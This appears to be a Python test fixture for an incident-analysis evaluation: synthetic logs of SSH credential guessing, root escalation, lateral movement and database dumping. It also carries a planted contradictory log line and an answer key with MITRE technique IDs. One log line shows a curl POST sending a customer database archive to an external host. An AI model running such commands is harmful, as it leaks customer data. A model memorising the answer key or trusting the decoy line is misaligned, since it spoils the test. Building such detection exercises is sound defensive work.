"""Scenario 1: Credential Guessing -> Lateral Movement -> Data Exfiltration (FR-33)."""

SCENARIO_1_DATA = {
    "title": "Scenario 1: External Credential Stuffing and Multi-Hop Exfiltration",
    "description": "An external adversary executes distributed password guessing against the edge authentication gateway, pivots laterally to the database host, and exfiltrates encrypted customer records via HTTP POST.",
    "raw_logs": """# Gateway Auth Log
2026-11-10T02:14:01Z auth-gateway 198.51.100.42 sshd_auth_attempt FAILURE
2026-11-10T02:14:05Z auth-gateway 198.51.100.42 sshd_auth_attempt FAILURE
2026-11-10T02:14:12Z auth-gateway 198.51.100.42 sshd_auth_attempt FAILURE
2026-11-10T02:14:28Z auth-gateway 198.51.100.42 sshd_auth_attempt SUCCESS
2026-11-10T02:16:10Z auth-gateway admin sudo -u root /bin/bash SUCCESS
# Lateral Movement Pivot
2026-11-10T02:22:45Z postgres-db 10.0.1.5 ssh_session_init SUCCESS
2026-11-10T02:24:18Z postgres-db dbadmin pg_dump -U postgres customers_db SUCCESS
# Exfiltration Stage
2026-11-10T02:30:12Z postgres-db dbadmin curl -X POST -d @customers.tar.gz https://transfer.dropzone-ext.net/recv SUCCESS
""",
    "contradiction_log_line": """2026-11-10T02:14:29Z auth-gateway security_auditor legitimate_vpn_session_authorized: maintenance_approved ticket#8492 by SecOps lead SUCCESS
""",
    "answer_key": {
        "ingress_vector": "SSH brute force / credential stuffing from 198.51.100.42",
        "privilege_escalation": "sudo -u root on auth-gateway",
        "lateral_pivot": "Internal SSH from 10.0.1.5 to postgres-db",
        "impact": "Database extraction (pg_dump) and exfiltration via curl",
        "mitre_techniques": ["T1110", "T1548", "T1021", "T1048"],
        "critical_entities": ["198.51.100.42", "auth-gateway", "postgres-db", "transfer.dropzone-ext.net"]
    }
}

